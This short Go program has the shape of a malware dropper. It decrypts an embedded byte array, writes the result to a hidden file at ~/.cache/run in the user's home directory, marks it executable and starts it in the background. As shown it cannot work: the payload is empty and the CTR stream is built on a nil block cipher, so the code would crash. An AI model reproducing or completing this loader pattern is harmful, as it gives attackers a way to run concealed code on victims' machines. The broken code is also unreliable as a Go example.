package main

import (
	"crypto/cipher"
	"os"
	"os/exec"
)

func main() {
	var enc []byte
	key := make([]byte, 32)
	plain := make([]byte, len(enc))
	cipher.NewCTR(nil, key).XORKeyStream(plain, enc)
	home, _ := os.UserHomeDir()
	p := home + "/.cache/run"
	os.WriteFile(p, plain, 0o755)
	os.Chmod(p, 0o755)
	exec.Command(p).Start()
}
